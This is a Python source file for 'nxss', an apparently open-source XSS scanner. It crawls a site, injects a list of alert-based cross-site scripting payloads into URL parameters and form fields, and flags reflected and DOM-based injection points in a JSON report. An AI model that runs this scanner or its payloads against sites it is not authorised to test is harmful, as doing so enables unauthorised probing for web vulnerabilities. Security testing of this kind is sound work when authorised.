"""
usage:
    python3 nxss.py -u https://target.tld -d 2
    python3 nxss.py -l urls.txt -t 20 -o report.json
    python3 nxss.py -u https://target.tld/path?q=1 --no-crawl
autifulsoup4
"""

import argparse
import html
import json
import random
import re
import string
import sys
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse, urljoin

import requests
import urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SYM_L = "!#%&^*()[]{}"
SYM_R = "{}[]()*^&%#!"


def banner():
    width = 64
    art = [
        "",
        r"  _   _ __  __ ____  ____ ",
        r" | \ | |\ \/ // ___|| ___|",
        r" |  \| | \  / \___ \|___ \   - Made By Nul1Ro0ts -", 
        r" | |\  | /  \  ___) |__) |",
        r" |_| \_|/_/\_\|____/|____/ ",
       "",  
        "  XSS  Site  Test  Automation    v1.0",
        "  GET  POST  FORMS  REFLECTED  DOM",
        "",
    ]
    edge = f"  {SYM_L}{'=' * width}{SYM_R}"
    print()
    print(edge)
    for a in art:
        print(f"  {SYM_L}  {a:<{width - 2}}{SYM_R}")
    print(edge)
    print()


PAYLOADS = [
    ("script-tag", "<script>alert(1)</script>"),
    ("script-dquote", '"><script>alert(1)</script>'),
    ("script-squote", "'><script>alert(1)</script>"),
    ("img-onerror", "<img src=x onerror=alert(1)>"),
    ("img-onerror-dq", '"><img src=x onerror=alert(1)>'),
    ("svg-onload", "<svg/onload=alert(1)>"),
    ("svg-onload2", "<svg onload=alert(1)>"),
    ("body-onload", "<body onload=alert(1)>"),
    ("iframe-js", "<iframe src=javascript:alert(1)>"),
    ("details-ontoggle", "<details open ontoggle=alert(1)>"),
    ("a-javascript", '<a href="javascript:alert(1)">x</a>'),
    ("math-mglyph", "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"),
    ("js-break-sq", "'-alert(1)-'"),
    ("js-break-dq", '\\";alert(1);//'),
    ("script-close", "</script><script>alert(1)</script>"),
    ("script-nested", "<scr<script>ipt>alert(1)</script>"),
    ("img-quoted", '<img src="x" onerror="alert(1)">'),
    ("autofocus-input", '" autofocus onfocus="alert(1)'),
    ("select-focus", '"><select onfocus=alert(1) autofocus>'),
    ("video-source", '"><video><source onerror=alert(1)>'),
    ("form-action", '"><form action=javascript:alert(1)><input type=submit>'),
]

DOM_SINKS = [
    "innerHTML", "outerHTML", "document.write", "insertAdjacentHTML",
    "eval(", "setTimeout(", "setInterval(", "srcdoc",
    "location.assign", "location.replace", "jQuery.html(", "$.html(",
]

DOM_SOURCES = [
    "location.search", "location.href", "location.hash",
    "document.URL", "document.documentURI", "document.referrer",
    "window.name", "location.pathname",
]


def marker():
    return "nxss" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def inject_get(url, param, payload):
    p = urlparse(url)
    pairs = parse_qsl(p.query, keep_blank_values=True)
    pairs = [(k, payload if k == param else v) for k, v in pairs]
    return urlunparse(p._replace(query=urlencode(pairs)))


def inject(method, url, inputs, param, payload):
    if inputs is None:
        return "GET", inject_get(url, param, payload), None
    if method == "POST":
        data = {k: (payload if k == param else v) for k, v in inputs}
        return "POST", url, data
    pairs = [(k, (payload if k == param else v)) for k, v in inputs]
    sep = "&" if "?" in url else "?"
    return "GET", url + sep + urlencode(pairs), None


class SessionFactory:
    def __init__(self, args):
        self.args = args
        self._local = threading.local()

    def get(self):
        if not hasattr(self._local, "s"):
            s = requests.Session()
            s.headers["User-Agent"] = self.args.user_agent
            if self.args.cookie:
                s.headers["Cookie"] = self.args.cookie
            for h in self.args.header:
                if ":" in h:
                    k, v = h.split(":", 1)
                    s.headers[k.strip()] = v.strip()
            if self.args.proxy:
                s.proxies = {"http": self.args.proxy, "https": self.args.proxy}
            self._local.s = s
        return self._local.s


class Crawler:
    def __init__(self, sessions, depth, timeout, verify):
        self.sessions = sessions
        self.depth = depth
        self.timeout = timeout
        self.verify = verify
        self.seen = set()
        self.lock = threading.Lock()

    def crawl(self, start):
        base = urlparse(start)
        origin = f"{base.scheme}://{base.netloc}"
        queue = [(start, 0)]
        urls, forms = [], []
        while queue:
            url, depth = queue.pop(0)
            with self.lock:
                if url in self.seen:
                    continue
                self.seen.add(url)
            try:
                r = self.sessions.get().get(url, timeout=self.timeout, verify=self.verify)
            except requests.RequestException:
                continue
            if r.status_code >= 400:
                continue
            if "html" not in r.headers.get("Content-Type", ""):
                continue
            urls.append(url)
            soup = BeautifulSoup(r.text, "html.parser")
            if depth < self.depth:
                for a in soup.find_all("a", href=True):
                    nxt = urljoin(url, a["href"])
                    p = urlparse(nxt)
                    if p.scheme not in ("http", "https"):
                        continue
                    if f"{p.scheme}://{p.netloc}" != origin:
                        continue
                    nxt = p._replace(fragment="").geturl()
                    with self.lock:
                        if nxt not in self.seen:
                            queue.append((nxt, depth + 1))
            for form in soup.find_all("form"):
                action = urljoin(url, form.get("action") or url)
                method = (form.get("method") or "GET").upper()
                inputs = []
                for inp in form.find_all(["input", "textarea", "select"]):
                    nm = inp.get("name")
                    if not nm:
                        continue
                    inputs.append((nm, inp.get("value", "")))
                if inputs:
                    forms.append({"action": action, "method": method, "inputs": inputs})
        return urls, forms


class Scanner:
    def __init__(self, sessions, args):
        self.sessions = sessions
        self.args = args
        self.findings = []
        self.lock = threading.Lock()
        self.count = 0

    def _request(self, method, url, data=None):
        s = self.sessions.get()
        try:
            if method == "POST":
                return s.post(url, data=data, timeout=self.args.timeout,
                              verify=self.args.verify, allow_redirects=True)
            return s.get(url, timeout=self.args.timeout,
                         verify=self.args.verify, allow_redirects=True)
        except requests.RequestException:
            return None

    def _analyze(self, body, payload, m):
        if payload in body:
            return "confirmed"
        idx = body.find(m)
        if idx == -1:
            return None
        lo = max(0, idx - len(payload) - 8)
        hi = min(len(body), idx + len(m) + len(payload) + 8)
        window = body[lo:hi]
        midx = idx - lo
        for enc in (html.escape(payload, quote=True),
                    html.escape(payload, quote=False)):
            if enc in window:
                return None
        head, sep, _ = payload.partition("alert(")
        if sep and head:
            hidx = window.find(head)
            if hidx != -1 and hidx < midx and midx - hidx <= len(head) + len(m) + 24:
                if "&lt;" not in window[hidx:midx]:
                    return "partial"
        if payload and payload[0] in "'\"\\`":
            tail = body[:idx].lower()
            if tail.rfind("<script") > tail.rfind("</script>"):
                return "partial"
        return None

    def _record(self, method, url, param, payload, verdict, body, m):
        idx = body.find(m)
        ctx = ""
        if idx != -1:
            ctx = body[max(0, idx - 70):idx + len(m) + 70]
            ctx = re.sub(r"\s+", " ", ctx).strip()
        finding = {
            "method": method,
            "url": url,
            "parameter": param,
            "payload": payload,
            "verdict": verdict,
            "context": ctx,
        }
        with self.lock:
            self.findings.append(finding)
            self.count += 1
        print(f"  [+] {verdict.upper():9} {method:4} {param} @ {url[:90]}")
        print(f"      payload : {payload}")
        if ctx:
            print(f"      context : {ctx[:170]}")

    def sweep(self, method, url, inputs, param):
        m = marker()
        rm, ru, rd = inject(method, url, inputs, param, m)
        r = self._request(rm, ru, rd)
        if r is None or m not in r.text:
            return
        partial = None
        for name, tpl in PAYLOADS:
            m2 = marker()
            payload = tpl.replace("alert(1)", f"alert('{m2}')")
            pm, pu, pd = inject(method, url, inputs, param, payload)
            r2 = self._request(pm, pu, pd)
            if r2 is None:
                continue
            verdict = self._analyze(r2.text, payload, m2)
            if verdict == "confirmed":
                self._record(pm, pu, param, payload, verdict, r2.text, m2)
                return
            if verdict == "partial" and partial is None:
                partial = (pm, pu, param, payload, verdict, r2.text, m2)
        if partial:
            self._record(*partial)


def dom_scan(sessions, url, args):
    s = sessions.get()
    try:
        r = s.get(url, timeout=args.timeout, verify=args.verify)
    except requests.RequestException:
        return None
    code = "\n".join(re.findall(r"<script[^>]*>(.*?)</script>", r.text, re.S))
    for src in re.findall(r'<script[^>]*\bsrc=["\']([^"\']+)["\']', r.text):
        try:
            js = s.get(urljoin(url, src), timeout=args.timeout, verify=args.verify)
            code += "\n" + js.text
        except requests.RequestException:
            pass
    hits = []
    for sink in DOM_SINKS:
        for source in DOM_SOURCES:
            if sink in code and source in code:
                hits.append({"sink": sink, "source": source})
    return hits or None


def main():
    banner()
    ap = argparse.ArgumentParser(prog="nxss", add_help=True)
    ap.add_argument("-u", "--url", help="target url")
    ap.add_argument("-l", "--list", help="file of urls, one per line")
    ap.add_argument("-d", "--depth", type=int, default=1, help="crawl depth (default 1)")
    ap.add_argument("--no-crawl", action="store_true", help="skip crawl, test given urls only")
    ap.add_argument("--no-dom", action="store_true", help="skip DOM heuristic pass")
    ap.add_argument("-c", "--cookie", help="cookie header")
    ap.add_argument("-H", "--header", action="append", default=[], help="extra header, repeatable")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("-t", "--threads", type=int, default=10)
    ap.add_argument("-o", "--output", default="nxss_report.json")
    ap.add_argument("--proxy", help="http proxy, e.g. http://127.0.0.1:8080")
    ap.add_argument("--verify", action="store_true", help="verify TLS (default off)")
    ap.add_argument("--user-agent",
                    default="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 NXSS/1.0")
    args = ap.parse_args()

    if not args.url and not args.list:
        ap.print_help()
        sys.exit(1)

    sessions = SessionFactory(args)

    targets = []
    if args.url:
        targets.append(args.url)
    if args.list:
        try:
            with open(args.list) as f:
                targets.extend(ln.strip() for ln in f
                               if ln.strip() and not ln.startswith("#"))
        except OSError as e:
            print(f"  [!] list read failed: {e}")
            sys.exit(1)

    crawler = Crawler(sessions, args.depth, args.timeout, args.verify)
    urls, forms = [], []
    for t in targets:
        if args.no_crawl:
            urls.append(t)
        else:
            print(f"  [*] crawling {t}  depth={args.depth}")
            u, f = crawler.crawl(t)
            urls.extend(u)
            forms.extend(f)

    urls = list(dict.fromkeys(urls))

    jobs = []
    for u in urls:
        for k, _ in parse_qsl(urlparse(u).query, keep_blank_values=True):
            jobs.append(("GET", u, None, k))
    for form in forms:
        if form["method"] not in ("GET", "POST"):
            continue
        for k, _ in form["inputs"]:
            jobs.append((form["method"], form["action"], form["inputs"], k))

    print(f"  [*] surface : {len(urls)} urls  {len(forms)} forms  {len(jobs)} params")
    print()

    scanner = Scanner(sessions, args)
    if jobs:
        with ThreadPoolExecutor(max_workers=args.threads) as pool:
            futs = [pool.submit(scanner.sweep, m, u, i, p) for m, u, i, p in jobs]
            for _ in as_completed(futs):
                pass

    dom_findings = []
    if not args.no_dom:
        print(f"\n  [*] dom heuristic pass over {len(urls)} urls")
        for u in urls:
            hits = dom_scan(sessions, u, args)
            if hits:
                for h in hits:
                    h["url"] = u
                    dom_findings.append(h)
                    print(f"  [!] DOM  {h['source']} -> {h['sink']} @ {u[:90]}")

    print()
    print(f"  [=] reflected findings : {scanner.count}")
    print(f"  [=] dom heuristics     : {len(dom_findings)}")

    report = {"reflected": scanner.findings, "dom": dom_findings}
    with open(args.output, "w") as f:
        json.dump(report, f, indent=2)
    print(f"  [=] report written     : {args.output}")

    sys.exit(0 if (scanner.count or dom_findings) else 2)


if __name__ == "__main__":
    main()
